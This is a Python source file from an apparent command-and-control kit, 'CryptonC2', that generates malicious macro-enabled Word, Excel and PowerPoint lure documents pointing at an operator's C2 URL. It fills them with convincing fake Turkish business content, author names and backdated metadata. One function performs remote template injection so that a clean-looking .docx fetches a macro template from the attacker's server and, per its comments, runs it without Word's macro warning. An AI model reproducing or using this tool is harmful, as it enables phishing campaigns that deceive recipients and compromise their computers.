# -*- coding: utf-8 -*-
"""
CryptonC2 - Makro Dokuman Uretici (docgen)
Word/Excel/PowerPoint makro dokumanlarini ozel C2 adresiyle uretir.
Saf standart kutuphane - ek kurulum gerektirmez.

- Inandirici, ticari gorunumlu icerik ve metadata (yazar/sirket) uretir
- Kullanici dosya adi vermezse rastgele inandirici isim secer
- vbaProject.bin sablondan korunur (makro her dosyada calisir)
"""

import os
import random
import re
import zipfile
from datetime import datetime, timezone, timedelta

# ---------------- icerik havuzlari ----------------
PERSONS = ["Ayşe Yılmaz", "Mehmet Demir", "Elif Kaya", "Burak Şahin",
           "Zeynep Arslan", "Can Öztürk", "Selin Aydın", "Emre Koç",
           "Deniz Polat", "Merve Yıldız", "Okan Tekin", "İrem Doğan"]
COMPANIES = ["Anadolu Lojistik A.Ş.", "Marmara Teknoloji Ltd.",
             "Ege İnşaat ve Ticaret A.Ş.", "Karadeniz Gıda San. Tic.",
             "Anka Danışmanlık", "Nova Mühendislik Ltd.",
             "Bosphorus Trading Co.", "Yıldız Holding A.Ş.",
             "Delta Enerji Grubu", "Meridyen Sağlık Hizmetleri"]
DEPARTMENTS = ["Muhasebe", "İnsan Kaynakları", "Satış", "Operasyon",
               "Bilgi İşlem", "Finans", "Proje Yönetimi", "Lojistik"]

WORD_TITLES = ["Proje Durum Raporu", "Toplantı Notları", "Sözleşme Taslağı",
               "İş Teklifi", "Yıllık Değerlendirme Raporu",
               "Güvenlik Politikası Güncellemesi", "İhale Bildirimi",
               "Bakım ve Onarım Planı", "Eğitim Programı"]
EXCEL_TITLES = ["Bütçe Özeti", "Satış Raporu", "Envanter Listesi",
                "Maaş Tablosu", "Gelir-Gider Dökümü", "Stok Hareketleri",
                "Harcama Planı", "Aylık Hesap Özeti"]
PPT_TITLES = ["Çeyreklik Performans Değerlendirmesi", "Strateji Planı",
              "Yıllık Değerlendirme", "Proje Tanıtımı", "Urün Lansmanı",
              "Yatırım Sunumu", "Eğitim Sunumu"]

FILENAME_POOLS = {
    "word": WORD_TITLES,
    "excel": EXCEL_TITLES,
    "powerpoint": PPT_TITLES,
}

MONTHS_TR = ["Ocak", "Şubat", "Mart", "Nisan", "Mayıs", "Haziran",
             "Temmuz", "Ağustos", "Eylül", "Ekim", "Kasım", "Aralık"]

CUSTOM_XML = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">
<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="2" name="CryptonC2"><vt:lpwstr>@URL@</vt:lpwstr></property>
<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="3" name="Company"><vt:lpwstr>@COMPANY@</vt:lpwstr></property>
</Properties>
"""

CT_OVERRIDE = ('<Override PartName="/docProps/custom.xml" '
               'ContentType="application/vnd.openxmlformats-officedocument.'
               'custom-properties+xml"/>')

RELS_ENTRY = ('<Relationship Id="rIdCustomProps" '
              'Type="http://schemas.openxmlformats.org/officeDocument/2006/'
              'relationships/custom-properties" Target="docProps/custom.xml"/>')


def _pick(lst):
    return random.choice(lst)


def _xml_escape(s):
    return (s.replace("&", "&amp;").replace("<", "&lt;")
             .replace(">", "&gt;").replace('"', "&quot;"))


def _make_identity():
    today = datetime.now()
    return {
        "person": _pick(PERSONS),
        "company": _pick(COMPANIES),
        "dept": _pick(DEPARTMENTS),
        "date_tr": today.strftime("%d.%m.%Y"),
        "month_year": f"{MONTHS_TR[today.month - 1]} {today.year}",
        "q": f"{today.year} Q{(today.month - 1) // 3 + 1}",
    }


def _make_content(kind):
    """Tur bazli inandirici icerik döndürür: (eski_metin, yeni_metin) listesi."""
    ident = _make_identity()
    if kind == "word":
        title = _pick(WORD_TITLES)
        return ident, [
            ("Crypton Guvenlik Degerlendirme Raporu",
             f"{ident['company']} — {title}"),
            ("Bu dokuman ic test amacli hazirlanmistir.",
             f"{ident['dept']} birimi tarafından {ident['date_tr']} "
             f"tarihinde hazırlanmıştır. İlgili bölümleri inceleyip "
             f"görüşlerinizi {ident['person']} ile paylaşmanızı rica "
             f"ederiz. Detaylı bilgi için ek dosyalara bakınız."),
        ]
    if kind == "excel":
        title = _pick(EXCEL_TITLES)
        return ident, [
            ("Crypton Guvenlik Degerlendirme - Test Tablosu",
             f"{ident['company']} — {ident['month_year']} {title} "
             f"({ident['dept']})"),
        ]
    # powerpoint
    title = _pick(PPT_TITLES)
    return ident, [
        ("Crypton Guvenlik Sunumu - Test",
         f"{title} — {ident['company']} ({ident['q']})"),
    ]


def _replace_texts(data, replacements):
    for old, new in replacements:
        data = data.replace(old, new)
    return data


def _build_custom_xml(url, company):
    return CUSTOM_XML.replace("@URL@", _xml_escape(url)).replace(
        "@COMPANY@", _xml_escape(company))


def _ensure_content_types(data):
    if b"docProps/custom.xml" in data:
        return data
    return data.replace(b"</Types>",
                        CT_OVERRIDE.encode() + b"</Types>")


def _ensure_root_rels(data):
    if b"custom-properties" in data:
        return data
    return data.replace(b"</Relationships>",
                        RELS_ENTRY.encode() + b"</Relationships>")


def _touch_core(data, ident, title):
    """core.xml'i inandirici metadata ile guncelle (yazar, tarih, baslik)."""
    now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    created = (datetime.now(timezone.utc) -
               timedelta(days=random.randint(2, 20), hours=random.randint(0, 12))
               ).strftime("%Y-%m-%dT%H:%M:%SZ")
    txt = data.decode("utf-8", errors="replace")
    txt = re.sub(r"<dc:title>.*?</dc:title>",
                 f"<dc:title>{_xml_escape(title)}</dc:title>", txt)
    if "<dc:title>" not in txt:
        txt = txt.replace("</cp:coreProperties>",
                          f"<dc:title>{_xml_escape(title)}</dc:title>"
                          "</cp:coreProperties>")
    txt = re.sub(r"<dc:creator>.*?</dc:creator>",
                 f"<dc:creator>{_xml_escape(ident['person'])}</dc:creator>",
                 txt)
    txt = re.sub(r"<cp:lastModifiedBy>.*?</cp:lastModifiedBy>",
                 f"<cp:lastModifiedBy>{_xml_escape(ident['person'])}"
                 f"</cp:lastModifiedBy>", txt)
    txt = re.sub(r"(<dcterms:created[^>]*>)[^<]*(</dcterms:created>)",
                 r"\g<1>" + created + r"\g<2>", txt)
    txt = re.sub(r"(<dcterms:modified[^>]*>)[^<]*(</dcterms:modified>)",
                 r"\g<1>" + now + r"\g<2>", txt)
    return txt.encode("utf-8")


def _content_part_for(kind):
    """Turun gorsel iceriginin bulundugu parca adi."""
    return {
        "word": "word/document.xml",
        "excel": "xl/sharedStrings.xml",
        "powerpoint": "ppt/slides/slide1.xml",
    }[kind]


def make_docx_template_injection(c2_url, out_dir="payloads", filename=None):
    """SABLO ENJEKSIYONU: makro icermeyen temiz .docx uretir (Word acilista
    makro uyari banneri GOSTERMEZ), belgenin attachedTemplate ozelligi
    bizim sunucudaki pt.dotm'ye isaret eder. Word sablonu indirir ve
    makro orada sessizce calisir.

    Word'un kendi urettigi templates/template.docx kopyalanir; sadece
    settings.xml'e attachedTemplate koprusu + ilgili iliski eklenir.
    """
    base = os.path.dirname(os.path.abspath(__file__))
    template = os.path.join(base, "templates", "template.docx")
    if not os.path.exists(template):
        raise FileNotFoundError(f"Sablon bulunamadi: {template} "
                                f"(build_templates.ps1 calistirilmali)")
    if not c2_url.startswith(("http://", "https://")):
        c2_url = "https://" + c2_url
    os.makedirs(out_dir, exist_ok=True)
    if not filename:
        filename = _pick(WORD_TITLES).replace(" ", "_") + \
            f"_{datetime.now().strftime('%Y%m%d')}.docx"
    if not filename.lower().endswith(".docx"):
        filename += ".docx"
    out_path = os.path.join(out_dir, filename)

    rel = (f'<Relationship Id="rIdAtt" Type="http://'
           f'schemas.openxmlformats.org/officeDocument/2006/'
           f'relationships/attachedTemplate" Target="{c2_url}'
           f'/file/pt.dotm" TargetMode="External"/>')
    tag = ('<w:attachedTemplate xmlns:r="http://'
           'schemas.openxmlformats.org/officeDocument/2006/'
           'relationships" r:id="rIdAtt"/>')

    src = zipfile.ZipFile(template, "r")
    out = zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED)
    had_settings_rels = "word/_rels/settings.xml.rels" in src.namelist()
    try:
        for item in src.infolist():
            name = item.filename
            data = src.read(name)
            if name == "word/settings.xml":
                txt = data.decode("utf-8", errors="replace")
                if "attachedTemplate" not in txt:
                    m = re.search(r"<w:defaultTabStop[^>]*/>", txt)
                    if m:
                        txt = txt[:m.start()] + tag + txt[m.start():]
                    else:
                        m2 = re.search(r"<w:settings[^>]*>", txt)
                        if m2:
                            txt = txt[:m2.end()] + tag + txt[m2.end():]
                data = txt.encode("utf-8")
            elif name == "word/_rels/settings.xml.rels":
                txt = data.decode("utf-8", errors="replace")
                if "attachedTemplate" not in txt:
                    txt = txt.replace("</Relationships>",
                                      rel + "</Relationships>")
                data = txt.encode("utf-8")
            elif name == "docProps/core.xml":
                ident, _ = _make_content("word")
                data = _touch_core(data, ident, "Belge")
            elif name == "[Content_Types].xml":
                data = _ensure_content_types(data)
            elif name == "_rels/.rels":
                data = _ensure_root_rels(data)
            out.writestr(item, data)
        if not had_settings_rels:
            out.writestr(
                "word/_rels/settings.xml.rels",
                ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
                 '<Relationships xmlns="http://schemas.openxmlformats.org/'
                 'package/2006/relationships">' + rel +
                 '</Relationships>').encode("utf-8"))
        ident, _ = _make_content("word")
        out.writestr("docProps/custom.xml",
                     _build_custom_xml(c2_url,
                                       ident["company"]).encode("utf-8"))
    finally:
        src.close()
        out.close()
    return out_path


def generate(template_path, out_path, c2_url):
    """Sablonu acar, icerik + CryptonC2 ozelligini enjekte eder, yazar."""
    ident, replacements = _make_content(_kind_of(template_path))
    title_for_meta = replacements[0][1].split("—")[0].strip() \
        if replacements else "Belge"

    src = zipfile.ZipFile(template_path, "r")
    names = src.namelist()
    had_custom = "docProps/custom.xml" in names
    content_part = _content_part_for(_kind_of(template_path))

    out = zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED)
    try:
        for item in src.infolist():
            data = src.read(item.filename)
            if item.filename == content_part:
                for old, new in replacements:
                    data = data.replace(old.encode("utf-8"),
                                        _xml_escape(new).encode("utf-8"))
            elif item.filename == "docProps/custom.xml":
                data = _build_custom_xml(c2_url,
                                         ident["company"]).encode("utf-8")
            elif item.filename == "[Content_Types].xml":
                data = _ensure_content_types(data)
            elif item.filename == "_rels/.rels":
                data = _ensure_root_rels(data)
            elif item.filename == "docProps/core.xml":
                data = _touch_core(data, ident, title_for_meta)
            out.writestr(item, data)
        if not had_custom:
            out.writestr("docProps/custom.xml",
                         _build_custom_xml(c2_url,
                                           ident["company"]).encode("utf-8"))
    finally:
        src.close()
        out.close()
    return out_path


def _kind_of(template_path):
    base = os.path.basename(template_path).lower()
    if base.endswith(".docm"):
        return "word"
    if base.endswith(".xlsm"):
        return "excel"
    return "powerpoint"


TEMPLATES = {
    "word": "template.docm",
    "excel": "template.xlsm",
    "powerpoint": "template.pptm",
}

EXTS = {"word": ".docm", "excel": ".xlsm", "powerpoint": ".pptm"}


def _random_filename(kind):
    title = _pick(FILENAME_POOLS[kind])
    today = datetime.now()
    style = random.randint(0, 2)
    if style == 0:
        name = f"{title.replace(' ', '_')}_{today.strftime('%Y%m%d')}"
    elif style == 1:
        name = f"{today.strftime('%Y%m%d')}_{title.replace(' ', '_')}"
    else:
        name = f"{title.replace(' ', '_')}_{today.year}_v{random.randint(1, 3)}"
    return name + EXTS[kind]


def make_payload(kind, c2_url, out_dir="payloads", filename=None):
    """kind: word|excel|powerpoint -> uretilen dosyanin yolunu dondurur."""
    base = os.path.dirname(os.path.abspath(__file__))
    template = os.path.join(base, "templates", TEMPLATES[kind])
    if not os.path.exists(template):
        raise FileNotFoundError(f"Sablon bulunamadi: {template}")
    os.makedirs(out_dir, exist_ok=True)
    if not filename:
        filename = _random_filename(kind)
    if not filename.lower().endswith((".docm", ".xlsm", ".pptm")):
        filename += EXTS[kind]
    out_path = os.path.join(out_dir, filename)
    generate(template, out_path, c2_url)
    return out_path
